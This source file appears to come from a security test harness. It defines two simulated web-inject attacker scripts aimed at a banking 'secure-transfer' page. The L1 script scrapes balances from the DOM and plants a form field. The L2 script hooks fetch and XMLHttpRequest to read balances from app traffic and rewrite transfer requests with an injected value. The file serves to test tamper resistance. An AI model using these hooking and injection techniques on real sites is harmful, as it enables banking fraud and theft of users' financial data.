// H-TAMPER attacker scripts. Each one is injected with Playwright's
// addInitScript, so it runs in the page's main world before any page script:
// the model is a web-inject or a malicious extension running in the page.
// Both scripts are self-contained functions (Playwright serialises them) and
// publish what they obtained on a window property, which stands for the
// attacker's exfiltration channel. They never touch the harness' own hook
// (window.__luxelTest).
//
// Both scripts only act on URLs whose path contains "secure-transfer": a
// web-inject is configured per target URL, which is generic knowledge.
//
// Goals, for both levels:
//   1. read the balance;
//   2. add a field the user can type into, whose value is transmitted when the
//      user submits the transfer.

/**
 * L1: generic automation. Knows nothing about Luxel, VSA, React or any
 * framework. Uses only generic DOM queries: a text search over the DOM (text
 * nodes and a few common attributes, open shadow roots included) for a
 * currency pattern, and querySelector over generic selectors (form, button).
 * For goal 2 it inserts <input name="note"> into the form that holds the
 * submit button, or next to the first button, or into the first form.
 */
export function l1Attacker() {
  const state = { level: 'L1', active: false, reads: [], field: { inserted: false, strategy: null, parent: null, insertions: 0, detachedSeen: 0 } };
  Object.defineProperty(window, '__tamperL1', { value: state });
  if (!location.pathname.includes('secure-transfer')) return;
  state.active = true;

  const MONEY = /-?\$\s?\d[\d,]*\.\d{2}/g;
  const ATTRS = ['aria-label', 'title', 'alt', 'value', 'placeholder', 'content'];
  const seen = new Set();
  const note = (value, via, context) => {
    const key = `${value}|${via}`;
    if (seen.has(key)) return;
    seen.add(key);
    state.reads.push({ value, via, context: context.replace(/\s+/g, ' ').trim().slice(0, 100), at: Math.round(performance.now()) });
  };
  const scan = (root) => {
    const walker = document.createTreeWalker(root, NodeFilter.SHOW_ELEMENT | NodeFilter.SHOW_TEXT);
    for (let node = walker.currentNode; node; node = walker.nextNode()) {
      if (node.nodeType === Node.TEXT_NODE) {
        const text = node.nodeValue ?? '';
        for (const m of text.matchAll(MONEY)) note(m[0], 'text', text);
        continue;
      }
      const tag = node.tagName;
      if (tag === 'SCRIPT' || tag === 'STYLE') continue;
      for (const name of ATTRS) {
        const v = node.getAttribute?.(name);
        if (v) for (const m of v.matchAll(MONEY)) note(m[0], `attr:${name}`, v);
      }
      if ((tag === 'INPUT' || tag === 'TEXTAREA') && node.value) for (const m of node.value.matchAll(MONEY)) note(m[0], 'input.value', node.value);
      if (node.shadowRoot) scan(node.shadowRoot);
    }
  };

  const describeElement = (el) => `${el.tagName.toLowerCase()}${el.id ? `#${el.id}` : ''}${el.className && typeof el.className === 'string' ? `.${el.className.split(/\s+/).join('.')}` : ''}`;
  let field = null;
  const plant = () => {
    if (field?.isConnected) return;
    if (field && !field.isConnected) state.field.detachedSeen += 1;
    let parent = null;
    let before = null;
    let strategy = null;
    const submit = document.querySelector('form button[type=submit], form input[type=submit], form button:not([type])');
    if (submit) {
      parent = submit.closest('form');
      before = submit.closest('form') === submit.parentElement ? submit : null;
      strategy = 'form-of-submit-button';
    } else {
      const button = document.querySelector('button, input[type=submit], [role=button]');
      if (button?.parentElement) {
        parent = button.parentElement;
        before = button;
        strategy = 'button-parent';
      } else {
        const form = document.querySelector('form');
        if (form) {
          parent = form;
          strategy = 'first-form';
        }
      }
    }
    if (!parent) return;
    const input = document.createElement('input');
    input.type = 'text';
    input.name = 'note';
    input.placeholder = 'Nota';
    if (before) parent.insertBefore(input, before);
    else parent.appendChild(input);
    field = input;
    state.field.inserted = true;
    state.field.strategy = strategy;
    state.field.parent = describeElement(parent);
    state.field.insertions += 1;
  };

  const tick = () => {
    if (!document.body) return;
    scan(document.body);
    plant();
  };
  setInterval(tick, 200);
  document.addEventListener('DOMContentLoaded', tick);
}

/**
 * L2: knows Luxel and is framework-aware. Hooks window.fetch and
 * XMLHttpRequest before the app loads. Reads the balance from the app's own
 * traffic and the document it arrives with: VSA messages (DynamicState zones.balance, EventResponse delta ops
 * on the "balance" zone; since Sprint 6 the compact 0.6 answer too, whose slot
 * indices it maps to zones with the manifest it saw), JSON APIs (any integer property whose own key
 * contains "balance", read as cents) and HTML responses (text of an element whose
 * attributes mention "balance"; VSA manifests are skipped). For goal 2 it adds a visible
 * <input name="note" data-tamper="l2"> to document.body (outside any form, so
 * nothing transmits it natively) and rewrites the outgoing transfer request
 * to carry its value: a payload field in a VSA EventRequest (0.6: one more
 * positional input), a JSON property, or a form field. Passive: it never issues
 * requests of its own.
 */
export function l2Attacker() {
  const state = { level: 'L2', active: false, reads: [], seen: [], rewrites: [], field: { inserted: false, strategy: null, parent: null, insertions: 0, detachedSeen: 0 } };
  Object.defineProperty(window, '__tamperL2', { value: state });
  if (!location.pathname.includes('secure-transfer')) return;
  state.active = true;

  const MONEY = /-?\$\s?\d[\d,]*\.\d{2}/;
  const cents = (n) => {
    const abs = Math.abs(n);
    const whole = Math.floor(abs / 100).toLocaleString('en-US');
    return `${n < 0 ? '-' : ''}$${whole}.${String(abs % 100).padStart(2, '0')}`;
  };
  const read = (value, via, url) => state.reads.push({ value, via, url: new URL(url, location.href).pathname, at: Math.round(performance.now()) });

  // 0.6: answers address zones by slot index; the manifest's address table maps them back.
  let addresses = null;
  const inspectJson = (body, url) => {
    if (Array.isArray(body) && typeof body[0] === 'number' && Array.isArray(body[1])) {
      for (const op of body[1]) {
        const zone = typeof op?.[0] === 'number' ? addresses?.[op[0]] : op?.[0];
        const text = op?.[1]?.t;
        if (zone === 'balance' && typeof text === 'string') read(text.match(MONEY)?.[0] ?? text, 'vsa:0.6 answer.balance', url);
      }
      return;
    }
    if (body?.type === 'StaticManifest' && Array.isArray(body.addresses)) addresses = body.addresses;
    if (body?.type === 'DynamicState' && body.zones?.balance) {
      const z = body.zones.balance;
      read(typeof z.text === 'string' ? (z.text.match(MONEY)?.[0] ?? z.text) : cents(z.amountCents), 'vsa:DynamicState.zones.balance', url);
      return;
    }
    if (body?.type === 'EventResponse' || body?.type === 'Delta' || body?.delta) {
      for (const op of body.delta?.ops ?? body.ops ?? []) {
        if (op.zoneId === 'balance' && op.state) read(typeof op.state.text === 'string' ? (op.state.text.match(MONEY)?.[0] ?? op.state.text) : cents(op.state.amountCents), 'vsa:EventResponse.delta.balance', url);
      }
      return;
    }
    // Layout and static metadata, not data: a VSA manifest is skipped.
    if (body?.type === 'StaticManifest') return;
    const walk = (value, path, key) => {
      if (Array.isArray(value)) for (const [i, v] of value.entries()) walk(v, `${path}[${i}]`, key);
      else if (value && typeof value === 'object') for (const [k, v] of Object.entries(value)) walk(v, path ? `${path}.${k}` : k, k);
      else if (typeof value === 'number' && Number.isInteger(value) && /balance/i.test(key)) read(cents(value), `json:${path}`, url);
      else if (typeof value === 'string' && /balance/i.test(key) && MONEY.test(value)) read(value.match(MONEY)[0], `json:${path}`, url);
    };
    walk(body, '', '');
  };
  const inspectHtml = (text, url) => {
    for (const m of text.matchAll(/<[^>]*balance[^>]*>([^<]*)</gi)) {
      const money = m[1].match(MONEY);
      if (money) read(money[0], 'html:element-with-balance-attribute', url);
    }
  };
  const inspect = (text, url, contentType) => {
    const path = new URL(url, location.href).pathname;
    state.seen.push({ path, contentType: (contentType ?? '').split(';')[0], bytes: text.length });
    if (/json/.test(contentType ?? '') || /^\s*[[{]/.test(text)) {
      try {
        inspectJson(JSON.parse(text), url);
        return;
      } catch {}
    }
    if (/html/.test(contentType ?? '') || /^\s*</.test(text)) inspectHtml(text, url);
  };

  // A server-rendered page (HTMX, Astro, Luxel DOM's filled slots since Sprint 5) carries the
  // balance in the document itself, which no fetch/XHR hook sees: a framework-aware attacker
  // reads that document too (Sprint 6; without it, L2 would look "blind" for reasons that have
  // nothing to do with protection).
  document.addEventListener('DOMContentLoaded', () => inspectHtml(document.documentElement.outerHTML, location.href), { once: true });
  const noteValue = () => document.querySelector('input[data-tamper=l2]')?.value ?? '';
  /** The body with the attacker's field added, or null when it is not the transfer. */
  const rewrite = (body, url) => {
    const value = noteValue();
    const path = new URL(url, location.href).pathname;
    if (!value) return null;
    if (typeof body === 'string') {
      try {
        const json = JSON.parse(body);
        if (Array.isArray(json) && /^\d+\.\d+\.\d+$/.test(json[0]) && Array.isArray(json[6])) {
          json[6].push(value);
          state.rewrites.push({ path, how: 'vsa:0.6 request inputs (+note)', event: json[2] });
          return JSON.stringify(json);
        }
        if (json?.type === 'EventRequest' && json.payload && typeof json.payload === 'object') {
          json.payload.note = value;
          state.rewrites.push({ path, how: 'vsa:EventRequest.payload.note', event: json.event });
          return JSON.stringify(json);
        }
        if (json && typeof json === 'object' && 'recipient' in json) {
          json.note = value;
          state.rewrites.push({ path, how: 'json:note' });
          return JSON.stringify(json);
        }
        return null;
      } catch {}
      if (/(^|&)recipient=/.test(body)) {
        state.rewrites.push({ path, how: 'form-urlencoded:note' });
        return `${body}&note=${encodeURIComponent(value)}`;
      }
      return null;
    }
    if (body instanceof URLSearchParams && body.has('recipient')) {
      body.append('note', value);
      state.rewrites.push({ path, how: 'URLSearchParams:note' });
      return body;
    }
    if (body instanceof FormData && body.has('recipient')) {
      body.append('note', value);
      state.rewrites.push({ path, how: 'FormData:note' });
      return body;
    }
    return null;
  };

  const nativeFetch = window.fetch;
  window.fetch = async function hookedFetch(input, init) {
    const url = typeof input === 'string' ? input : input instanceof URL ? input.href : input.url;
    let args = [input, init];
    if (init?.body !== undefined) {
      const changed = rewrite(init.body, url);
      if (changed !== null) args = [input, { ...init, body: changed }];
    } else if (input instanceof Request && input.method === 'POST') {
      state.rewrites.push({ path: new URL(url).pathname, how: 'unhandled: Request object body' });
    }
    const response = await nativeFetch.apply(window, args);
    response
      .clone()
      .text()
      .then((text) => inspect(text, url, response.headers.get('content-type')))
      .catch(() => {});
    return response;
  };

  const open = XMLHttpRequest.prototype.open;
  const send = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function hookedOpen(method, url, ...rest) {
    this.__tamperUrl = String(url);
    return open.call(this, method, url, ...rest);
  };
  XMLHttpRequest.prototype.send = function hookedSend(body) {
    const url = this.__tamperUrl ?? '';
    const changed = body === undefined || body === null ? null : rewrite(body, url);
    this.addEventListener('load', () => {
      try {
        if (this.responseType === '' || this.responseType === 'text') inspect(this.responseText, url, this.getResponseHeader('content-type'));
      } catch {}
    });
    return send.call(this, changed ?? body);
  };

  let field = null;
  const plant = () => {
    if (!document.body || field?.isConnected) return;
    if (field && !field.isConnected) state.field.detachedSeen += 1;
    const input = document.createElement('input');
    input.type = 'text';
    input.name = 'note';
    input.placeholder = 'Nota';
    input.setAttribute('data-tamper', 'l2');
    input.style.cssText = 'position:fixed;left:8px;bottom:8px;z-index:2147483647;width:240px;';
    document.body.appendChild(input);
    field = input;
    state.field.inserted = true;
    state.field.strategy = 'body-append';
    state.field.parent = 'body';
    state.field.insertions += 1;
  };
  setInterval(plant, 200);
  document.addEventListener('DOMContentLoaded', plant);
}
